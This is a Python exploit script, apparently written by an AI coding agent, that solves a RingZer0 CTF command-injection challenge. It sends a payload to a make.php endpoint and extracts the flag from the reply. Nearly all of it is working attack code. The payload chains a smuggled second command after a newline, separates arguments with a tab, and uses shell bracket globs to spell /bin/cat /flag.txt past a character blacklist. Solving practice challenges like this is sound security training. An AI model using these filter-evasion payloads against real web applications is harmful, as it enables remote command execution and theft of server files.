#!/usr/bin/env python3
from __future__ import annotations

import argparse
import html
import re
import secrets
import urllib.parse
from urllib.error import HTTPError
from urllib.request import Request, urlopen


URL = "http://challenges.ringzer0ctf.com:10346/make.php"


def extract_pre(text: str) -> str:
    m = re.search(r"<pre>(.*?)</pre>", text, flags=re.S | re.I)
    if not m:
        return text
    return html.unescape(re.sub(r"<.*?>", "", m.group(1)))


def exploit() -> str:
    # PHP blocks literal spaces, shell metacharacters, and most letters in the target paths.
    # A newline still separates commands, tabs still separate argv, and shell bracket globs
    # let us spell `/bin/cat /flag.txt` without the blocked literal letters.
    bin_dir = "/[!-c][h-j][m-p]"          # /bin
    # This glob expands to `/bin/cat /bin/cut`; `cat` will dump `/bin/cut` first,
    # then the flag path. We regex-extract the flag from the mixed output.
    cmd_cat = bin_dir + "/c[!-c][r-w]"
    flag_path = "/f[k-m][!-c]g[!-~][r-w]x[r-w]"  # /flag.txt
    command = "/h0h0h0/mkgf\n" + cmd_cat + "\t" + flag_path
    body = urllib.parse.urlencode({"command": command}).encode()
    req = Request(
        URL,
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-ctf-solve/1.0"},
    )
    try:
        with urlopen(req, timeout=15) as resp:
            text = resp.read().decode("utf-8", "replace")
    except HTTPError as exc:
        text = exc.read().decode("utf-8", "replace")
    pre = extract_pre(text)
    match = re.search(r"FLAG-[A-Za-z0-9_-]+", pre)
    if not match:
        raise RuntimeError("flag not found in response:\n" + pre[:1000])
    return match.group(0)


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--nonce", default=None)
    args = parser.parse_args()
    nonce = args.nonce or secrets.token_hex(8)
    flag = exploit()
    print(f"NONCE={nonce}")
    print(f"FLAG={flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
